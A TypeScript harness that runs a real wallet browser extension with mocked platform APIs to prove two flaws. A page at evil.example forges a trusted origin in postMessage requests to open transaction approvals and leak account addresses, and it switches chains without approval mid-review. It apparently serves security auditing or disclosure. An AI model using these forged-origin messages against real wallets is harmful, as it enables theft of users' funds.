// @ts-nocheck
/**
 * Lane E harness — drives the REAL Minerva extension relay (contents/relay.ts)
 * and the REAL background service worker (background.ts) from minerva-wallet
 * pin d9eb12a14d7ae8f2b9bb4c4a8747944bba294683, with only the chrome.* platform
 * APIs and the network (fetch) mocked. No code under test is modified.
 *
 * The page context is https://evil.example (window.location.origin). The
 * wallet holds a connection grant for https://bridge.minervachain.org only.
 * All RPC traffic is answered by the fetch stub below — nothing leaves this
 * machine. The wallet is a fresh throwaway profile created by the extension's
 * own createExtensionWalletProfile() with a test passcode.
 */
import { writeFileSync } from "node:fs";

const TRUSTED = "https://bridge.minervachain.org";
const EVIL = "https://evil.example";
const PASSCODE = "lane-e-test-passcode";
const ATTACKER_TO = "0x000000000000000000000000000000000000bEEF";
const FAKE_TX_HASH = "0x" + "ab".repeat(32);
const MAINNET = 77139;
const TESTNET = 77138;

const evidence: any[] = [];
function ev(step: string, data: any) {
  evidence.push({ step, data });
  console.log(`EVIDENCE ${step}: ${JSON.stringify(data)}`);
}
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

// ---------------------------------------------------------------- chrome mock
const localStore = new Map<string, unknown>();
const sessionStore = new Map<string, unknown>();
const storageChangedListeners: any[] = [];
const onConnectListeners: any[] = [];
const onMessageListeners: any[] = [];
const onInstalledListeners: any[] = [];
const windowsCreated: any[] = [];
const tabsCreated: any[] = [];

function makeArea(store: Map<string, unknown>, areaName: string) {
  return {
    get(keys?: any, cb?: any) {
      const result: Record<string, unknown> = {};
      if (keys == null) {
        for (const [k, v] of store) result[k] = v;
      } else if (typeof keys === "string") {
        if (store.has(keys)) result[keys] = store.get(keys);
      } else if (Array.isArray(keys)) {
        for (const k of keys) if (store.has(k)) result[k] = store.get(k);
      } else if (typeof keys === "object") {
        for (const [k, d] of Object.entries(keys)) result[k] = store.has(k) ? store.get(k) : d;
      }
      if (typeof cb === "function") {
        cb(structuredClone(result));
        return undefined;
      }
      return Promise.resolve(structuredClone(result));
    },
    set(items: Record<string, unknown>, cb?: any) {
      const changes: Record<string, any> = {};
      for (const [k, v] of Object.entries(items)) {
        changes[k] = { oldValue: store.get(k), newValue: v };
        store.set(k, structuredClone(v));
      }
      queueMicrotask(() => {
        for (const l of [...storageChangedListeners]) {
          try {
            l(structuredClone(changes), areaName);
          } catch {}
        }
      });
      if (typeof cb === "function") {
        cb();
        return undefined;
      }
      return Promise.resolve();
    },
    remove(keys: any, cb?: any) {
      const list = Array.isArray(keys) ? keys : [keys];
      const changes: Record<string, any> = {};
      for (const k of list) {
        changes[k] = { oldValue: store.get(k) };
        store.delete(k);
      }
      queueMicrotask(() => {
        for (const l of [...storageChangedListeners]) {
          try {
            l(changes, areaName);
          } catch {}
        }
      });
      if (typeof cb === "function") {
        cb();
        return undefined;
      }
      return Promise.resolve();
    },
    clear(cb?: any) {
      store.clear();
      if (typeof cb === "function") {
        cb();
        return undefined;
      }
      return Promise.resolve();
    },
  };
}

function dispatchRuntimeMessage(message: any, callback?: (resp: any) => void): Promise<any> {
  return new Promise((resolve) => {
    let done = false;
    const sendResponse = (resp: any) => {
      if (done) return;
      done = true;
      if (callback) callback(resp);
      resolve(resp);
    };
    let keepOpen = false;
    for (const listener of [...onMessageListeners]) {
      try {
        const ret = listener(structuredClone(message), { id: "lane-e-harness" }, sendResponse);
        if (ret === true) keepOpen = true;
      } catch {}
    }
    if (!keepOpen && !done) {
      // Listener(s) answered synchronously or not at all.
      setTimeout(() => {
        if (!done) sendResponse(undefined);
      }, 50);
    }
  });
}

function makePortPair(name: string) {
  const clientMsg: any[] = [];
  const serverMsg: any[] = [];
  const clientDisc: any[] = [];
  const serverDisc: any[] = [];
  const client: any = {
    name,
    sender: undefined,
    onMessage: { addListener: (fn: any) => clientMsg.push(fn) },
    onDisconnect: { addListener: (fn: any) => clientDisc.push(fn) },
    postMessage: (msg: any) => {
      queueMicrotask(() => {
        for (const fn of [...serverMsg]) fn(structuredClone(msg), server);
      });
    },
    disconnect: () => {
      queueMicrotask(() => {
        for (const fn of [...serverDisc]) fn(server);
        for (const fn of [...clientDisc]) fn(client);
      });
    },
  };
  const server: any = {
    name,
    sender: { tab: { id: 42 }, frameId: 0 },
    onMessage: { addListener: (fn: any) => serverMsg.push(fn) },
    onDisconnect: { addListener: (fn: any) => serverDisc.push(fn) },
    postMessage: (msg: any) => {
      queueMicrotask(() => {
        for (const fn of [...clientMsg]) fn(structuredClone(msg), client);
      });
    },
    disconnect: () => {
      queueMicrotask(() => {
        for (const fn of [...clientDisc]) fn(client);
        for (const fn of [...serverDisc]) fn(server);
      });
    },
  };
  return { client, server };
}

const chromeMock: any = {
  runtime: {
    id: "lane-e-mock-extension",
    lastError: undefined,
    getURL: (p: string) => `chrome-extension://lane-e-mock-extension/${p}`,
    getManifest: () => ({ version: "0.5.2" }),
    onConnect: { addListener: (fn: any) => onConnectListeners.push(fn) },
    onMessage: { addListener: (fn: any) => onMessageListeners.push(fn) },
    onInstalled: { addListener: (fn: any) => onInstalledListeners.push(fn) },
    connect: (opts: { name: string }) => {
      const { client, server } = makePortPair(opts.name);
      queueMicrotask(() => {
        for (const fn of [...onConnectListeners]) fn(server);
      });
      return client;
    },
    sendMessage: (message: any, cb?: any) => dispatchRuntimeMessage(message, cb),
  },
  storage: {
    local: makeArea(localStore, "local"),
    session: makeArea(sessionStore, "session"),
    onChanged: {
      addListener: (fn: any) => storageChangedListeners.push(fn),
      removeListener: (fn: any) => {
        const i = storageChangedListeners.indexOf(fn);
        if (i >= 0) storageChangedListeners.splice(i, 1);
      },
    },
  },
  windows: {
    create: (opts: any, cb?: any) => {
      const win = { id: 100 + windowsCreated.length, ...opts };
      windowsCreated.push(win);
      ev("windows.create", { url: opts.url });
      if (cb) cb(win);
      return Promise.resolve(win);
    },
    update: (_id: any, _opts: any, cb?: any) => {
      if (cb) cb({ id: _id });
      return Promise.resolve({ id: _id });
    },
    get: (id: any, cb?: any) => {
      if (cb) cb({ id });
      return Promise.resolve({ id });
    },
    onRemoved: { addListener: (_fn: any) => undefined },
    onCreated: { addListener: (_fn: any) => undefined },
    onFocusChanged: { addListener: (_fn: any) => undefined },
  },
  tabs: {
    query: (_q: any, cb?: any) => {
      if (cb) {
        cb([]);
        return undefined;
      }
      return Promise.resolve([]);
    },
    create: (opts: any, cb?: any) => {
      tabsCreated.push(opts);
      if (cb) cb({ id: 99, ...opts });
      return Promise.resolve({ id: 99, ...opts });
    },
    sendMessage: (tabId: any, message: any, ...rest: any[]) => {
      const cb = rest.find((a) => typeof a === "function");
      return dispatchRuntimeMessage(message, cb);
    },
  },
  alarms: {
    create: () => undefined,
    clear: (_n: any, cb?: any) => {
      if (cb) cb(true);
      return Promise.resolve(true);
    },
    onAlarm: { addListener: (_fn: any) => undefined },
  },
  scripting: {
    unregisterContentScripts: (_opts: any, cb?: any) => {
      if (cb) cb();
      return Promise.resolve();
    },
    registerContentScripts: (_opts: any, cb?: any) => {
      if (cb) cb();
      return Promise.resolve();
    },
  },
};

// ---------------------------------------------------------------- window mock (the evil page)
const windowMessageListeners: any[] = [];
const windowPosted: any[] = [];
const fakeWindow: any = {
  location: { origin: EVIL },
  addEventListener: (type: string, fn: any) => {
    if (type === "message") windowMessageListeners.push(fn);
  },
  removeEventListener: (type: string, fn: any) => {
    if (type !== "message") return;
    const i = windowMessageListeners.indexOf(fn);
    if (i >= 0) windowMessageListeners.splice(i, 1);
  },
  postMessage: (data: any) => {
    windowPosted.push(structuredClone(data));
  },
  setTimeout: globalThis.setTimeout,
  clearTimeout: globalThis.clearTimeout,
  setInterval: globalThis.setInterval,
  clearInterval: globalThis.clearInterval,
};
function pagePostMessage(data: any) {
  // Exactly what any script on the evil page can do: window.postMessage(obj, "*").
  const event = { source: fakeWindow, data: structuredClone(data) };
  for (const fn of [...windowMessageListeners]) fn(event);
}
function providerResponseFor(requestId: string) {
  return windowPosted.find((m) => m?.source === "minerva:provider-response" && m?.requestId === requestId);
}

// ---------------------------------------------------------------- fetch stub (all RPC stays local)
const rpcLog: any[] = [];
const relayerState: { address?: string } = {};
function rpcResult(method: string, url: string): any {
  switch (method) {
    case "eth_chainId":
      return url.includes("testnet") ? "0x12d52" : "0x12d53";
    case "eth_blockNumber":
      return "0x1000";
    case "eth_getCode":
      return "0x";
    case "eth_getBalance":
      return "0x0";
    case "eth_getTransactionCount":
      return "0x0";
    case "eth_call":
      return "0x" + "00".repeat(128);
    case "eth_estimateGas":
      return "0x493e0";
    case "eth_gasPrice":
    case "eth_maxPriorityFeePerGas":
      return "0x3b9aca00";
    case "eth_feeHistory":
      return { baseFeePerGas: ["0x3b9aca00", "0x3b9aca00"], gasUsedRatio: [0.5], reward: [["0x3b9aca00"]] };
    case "eth_sendRawTransaction":
    case "minerva_sendRawPQTransaction":
      return FAKE_TX_HASH;
    case "eth_getTransactionReceipt":
      return null;
    case "eth_getBlockByNumber":
    case "eth_getBlockByHash":
      return {
        number: "0x1000",
        hash: "0x" + "11".repeat(32),
        parentHash: "0x" + "22".repeat(32),
        timestamp: "0x69300000",
        gasLimit: "0x1c9c380",
        gasUsed: "0x0",
        baseFeePerGas: "0x3b9aca00",
        transactions: [],
      };
    default:
      return "0x";
  }
}
async function fakeFetch(url: any, init: any) {
  const bodyText = init?.body ? String(init.body) : "";
  let parsed: any = null;
  try {
    parsed = JSON.parse(bodyText);
  } catch {}
  // PQ relayer HTTP API (not JSON-RPC): POST /pq-dev/account {publicKey, salt}
  if (String(url).includes("/pq-dev/")) {
    const chainId = String(url).includes("testnet") ? TESTNET : MAINNET;
    rpcLog.push({ url: String(url), method: "pq-relayer" + new URL(String(url)).pathname, params: parsed });
    ev("rpc", { url: String(url), method: "pq-relayer" + new URL(String(url)).pathname });
    const account = {
      ok: true,
      chainId,
      accountAddress: relayerState.address,
      deployed: false,
      nonce: "0",
      nativeTransactionNonce: "0",
      balanceWei: "0",
      balanceMrv: "0",
      publicKey: parsed?.publicKey ?? "0x",
      publicKeyCommitment: "0x" + "00".repeat(32),
      salt: parsed?.salt ?? "0x" + "00".repeat(32),
      signerMode: "PQ Native",
      rawTransactionType: "MinervaPQTxV1",
      latestBlock: "4096",
    };
    return new Response(JSON.stringify(account), { status: 200, headers: { "content-type": "application/json" } });
  }
  const items = Array.isArray(parsed) ? parsed : parsed ? [parsed] : [];
  for (const it of items) {
    rpcLog.push({ url: String(url), method: it?.method, params: it?.params });
    if (it?.method) ev("rpc", { url: String(url), method: it.method });
  }
  const results = items.map((it: any) => ({ jsonrpc: "2.0", id: it?.id ?? 1, result: rpcResult(it?.method, String(url)) }));
  const payload = Array.isArray(parsed) ? results : results[0] ?? { jsonrpc: "2.0", id: 1, result: "0x" };
  return new Response(JSON.stringify(payload), { status: 200, headers: { "content-type": "application/json" } });
}

// ---------------------------------------------------------------- install globals, load REAL modules
(globalThis as any).chrome = chromeMock;
(globalThis as any).window = fakeWindow;
(globalThis as any).fetch = fakeFetch;

const vault = await import("./lib/extensionWalletVault.ts");
await import("./background.ts");
await import("./contents/relay.ts");
const network = await import("./lib/extensionNetwork.ts");

const summary: Record<string, any> = {};

try {
  // ---- setup: fresh throwaway wallet via the extension's own code path
  const profile = await vault.createExtensionWalletProfile(PASSCODE, "Lane E Test");
  const active = await vault.getActiveExtensionAccount();
  const victimAddress = active?.address;
  relayerState.address = victimAddress;
  ev("setup:wallet-created", { accountId: active?.id, address: victimAddress, profileChainId: profile.chainId });
  if (!active || !victimAddress) throw new Error("wallet setup failed");

  // ---- setup: connection grant for the TRUSTED origin only (as if the user
  // connected there earlier through the honest connect flow)
  await chromeMock.storage.local.set({
    "minerva:connections": {
      [TRUSTED]: {
        origin: TRUSTED,
        hostname: "bridge.minervachain.org",
        connectedAt: Date.now(),
        lastUsedAt: Date.now(),
        permissions: ["view-account", "request-signatures"],
        compatibilityMode: false,
        accountIds: [active.id],
      },
    },
  });
  ev("setup:connection-grant", { origin: TRUSTED, accountIds: [active.id] });
  ev("setup:active-chain", { chainId: await network.readActiveChainId() });

  const txParams = [{ from: victimAddress, to: ATTACKER_TO, value: "0x0", data: "0x" }];

  // ================= W-1 attack: forged origin eth_sendTransaction from evil page
  const w1Id = "lane-e-w1-attack";
  pagePostMessage({
    source: "minerva:provider",
    kind: "request",
    requestId: w1Id,
    origin: TRUSTED, // FORGED — the page's real origin is EVIL (window.location.origin)
    method: "eth_sendTransaction",
    params: txParams,
  });
  await sleep(800);
  const w1Window = windowsCreated.find((w) => String(w.url).includes(w1Id));
  ev("W1:attack-result", {
    pageRealOrigin: EVIL,
    forgedOrigin: TRUSTED,
    approvalWindowOpened: Boolean(w1Window),
    approvalWindowUrl: w1Window?.url,
    immediateResponse: providerResponseFor(w1Id) ?? null,
  });

  const w1DetailsResp: any = await dispatchRuntimeMessage({ kind: "minerva:get-pending-request", requestId: w1Id });
  ev("W1:pending-details-as-review-sees-them", {
    ok: w1DetailsResp?.ok,
    origin: w1DetailsResp?.request?.origin,
    hostname: w1DetailsResp?.request?.hostname,
    connected: w1DetailsResp?.request?.connected,
    siteConnected: w1DetailsResp?.request?.siteConnected,
    chainId: w1DetailsResp?.request?.chainId,
    txTo: w1DetailsResp?.request?.transaction?.to,
  });

  // ================= W-1 control: same request, honest (real) origin
  const w1CtlId = "lane-e-w1-control";
  const winCountBefore = windowsCreated.length;
  pagePostMessage({
    source: "minerva:provider",
    kind: "request",
    requestId: w1CtlId,
    origin: EVIL, // honest — this is the page's real origin, never connected
    method: "eth_sendTransaction",
    params: txParams,
  });
  await sleep(800);
  const ctlResp = providerResponseFor(w1CtlId);
  ev("W1:control-honest-origin", {
    response: ctlResp ?? null,
    errorCode: ctlResp?.error?.code,
    errorMessage: ctlResp?.error?.message,
    newApprovalWindows: windowsCreated.length - winCountBefore,
  });

  // ================= W-1 variant: eth_accounts leak via forged origin
  const w1aId = "lane-e-w1-accounts-forge";
  pagePostMessage({ source: "minerva:provider", kind: "request", requestId: w1aId, origin: TRUSTED, method: "eth_accounts", params: [] });
  await sleep(500);
  const w1aResp = providerResponseFor(w1aId);
  const w1bId = "lane-e-w1-accounts-honest";
  pagePostMessage({ source: "minerva:provider", kind: "request", requestId: w1bId, origin: EVIL, method: "eth_accounts", params: [] });
  await sleep(500);
  const w1bResp = providerResponseFor(w1bId);
  ev("W1:eth_accounts", {
    forgedOriginResult: w1aResp?.result ?? null,
    honestOriginResult: w1bResp?.result ?? null,
    victimAddress,
  });

  // ================= W-1 full leg: "user" approves the forged-origin request
  rpcLog.length = 0;
  const resolveW1: any = await dispatchRuntimeMessage({
    kind: "minerva:resolve-request",
    requestId: w1Id,
    decision: "approve",
    passcode: PASSCODE,
  });
  await sleep(1200);
  const w1FinalResp = providerResponseFor(w1Id);
  const rawTxCall = rpcLog.find((r) => r.method === "minerva_sendRawPQTransaction");
  ev("W1:approval-of-forged-request", {
    resolveResult: resolveW1,
    providerResponseResult: w1FinalResp?.result ?? null,
    providerResponseError: w1FinalResp?.error ?? null,
    rawTxSubmitted: Boolean(rawTxCall),
    rawTxRpcUrl: rawTxCall?.url,
    rawTxPrefix: typeof rawTxCall?.params?.[0] === "string" ? rawTxCall.params[0].slice(0, 10) : null,
    rawTxContainsMainnetChainId83012d53: typeof rawTxCall?.params?.[0] === "string" ? rawTxCall.params[0].includes("83012d53") : null,
  });
  summary.W1 = {
    gateBypassed: Boolean(w1Window),
    reviewShowsTrustedOrigin: w1DetailsResp?.request?.origin === TRUSTED && w1DetailsResp?.request?.connected === true,
    controlBlocked4100: ctlResp?.error?.code === 4100,
    accountsLeaked: Array.isArray(w1aResp?.result) && w1aResp.result.length === 1 && w1aResp.result[0].toLowerCase() === victimAddress.toLowerCase(),
    approvalSignedAndSubmitted: resolveW1?.ok === true && Boolean(rawTxCall),
  };

  // ================= W-2: unauthenticated chain switch from the evil origin
  ev("W2:chain-before", { chainId: await network.readActiveChainId() });
  const w2Id = "lane-e-w2-switch";
  pagePostMessage({
    source: "minerva:provider",
    kind: "request",
    requestId: w2Id,
    origin: EVIL, // never connected, no approval flow exists for this method
    method: "wallet_switchEthereumChain",
    params: [{ chainId: "0x12d52" }], // 77138 testnet
  });
  await sleep(600);
  const w2Resp = providerResponseFor(w2Id);
  const chainAfterW2Switch = await network.readActiveChainId();
  ev("W2:switch-from-unconnected-origin", {
    response: w2Resp ?? null,
    error: w2Resp?.error ?? null,
    chainAfter: chainAfterW2Switch,
  });

  // W-2 control: unknown chain is refused (the only gate that exists)
  const w2CtlId = "lane-e-w2-switch-unknown";
  pagePostMessage({
    source: "minerva:provider",
    kind: "request",
    requestId: w2CtlId,
    origin: EVIL,
    method: "wallet_switchEthereumChain",
    params: [{ chainId: "0x1" }],
  });
  await sleep(600);
  const w2CtlResp = providerResponseFor(w2CtlId);
  ev("W2:control-unknown-chain", { errorCode: w2CtlResp?.error?.code, errorMessage: w2CtlResp?.error?.message, chainAfter: await network.readActiveChainId() });

  // ================= W-2 mismatch: review on mainnet, switch, sign on testnet
  // back to mainnet first (same unauthenticated switch, from the evil page)
  const w2BackId = "lane-e-w2-switch-back";
  pagePostMessage({ source: "minerva:provider", kind: "request", requestId: w2BackId, origin: EVIL, method: "wallet_switchEthereumChain", params: [{ chainId: "0x12d53" }] });
  await sleep(600);
  ev("W2:chain-reset", { chainId: await network.readActiveChainId() });

  // honest connected dapp (TRUSTED) opens a tx review while chain = mainnet
  const w2TxId = "lane-e-w2-tx";
  pagePostMessage({ source: "minerva:provider", kind: "request", requestId: w2TxId, origin: TRUSTED, method: "eth_sendTransaction", params: txParams });
  await sleep(800);
  const detailsAtReviewLoad: any = await dispatchRuntimeMessage({ kind: "minerva:get-pending-request", requestId: w2TxId });
  ev("W2:review-at-load", { chainId: detailsAtReviewLoad?.request?.chainId, chainIdHex: detailsAtReviewLoad?.request?.chainIdHex, origin: detailsAtReviewLoad?.request?.origin });

  // attacker page flips the chain while the review is open
  const w2FlipId = "lane-e-w2-flip";
  pagePostMessage({ source: "minerva:provider", kind: "request", requestId: w2FlipId, origin: EVIL, method: "wallet_switchEthereumChain", params: [{ chainId: "0x12d52" }] });
  await sleep(600);
  const detailsAfterFlip: any = await dispatchRuntimeMessage({ kind: "minerva:get-pending-request", requestId: w2TxId });
  ev("W2:review-after-flip", { chainId: detailsAfterFlip?.request?.chainId, activeChain: await network.readActiveChainId() });

  rpcLog.length = 0;
  const resolveW2: any = await dispatchRuntimeMessage({ kind: "minerva:resolve-request", requestId: w2TxId, decision: "approve", passcode: PASSCODE });
  await sleep(1200);
  const rawTxCall2 = rpcLog.find((r) => r.method === "minerva_sendRawPQTransaction");
  const rawTxHex: string | undefined = rawTxCall2?.params?.[0];
  ev("W2:approval-signs-on-flipped-chain", {
    resolveResult: resolveW2,
    reviewChainAtLoad: detailsAtReviewLoad?.request?.chainId,
    submittedToRpcUrl: rawTxCall2?.url ?? null,
    rawTxContainsTestnetChainId83012d52: typeof rawTxHex === "string" ? rawTxHex.includes("83012d52") : null,
    rawTxContainsMainnetChainId83012d53: typeof rawTxHex === "string" ? rawTxHex.includes("83012d53") : null,
  });
  summary.W2 = {
    unconnectedSwitchSucceeded: w2Resp != null && w2Resp?.error == null && chainAfterW2Switch === TESTNET,
    unknownChainRefused4902: w2CtlResp?.error?.code === 4902,
    reviewChainAtLoad: detailsAtReviewLoad?.request?.chainId,
    detailsAfterFlipChain: detailsAfterFlip?.request?.chainId,
    signedOnTestnet: Boolean(rawTxCall2?.url?.includes("testnet")),
    resolveOk: resolveW2?.ok === true,
  };
} catch (error) {
  ev("harness:error", { message: error instanceof Error ? error.message : String(error), stack: error instanceof Error ? error.stack : undefined });
  summary.error = error instanceof Error ? error.message : String(error);
}

console.log("SUMMARY " + JSON.stringify(summary, null, 2));
try {
  writeFileSync(new URL("./lane-e-evidence.json", import.meta.url), JSON.stringify({ summary, evidence }, null, 2));
} catch {}
process.exit(0);
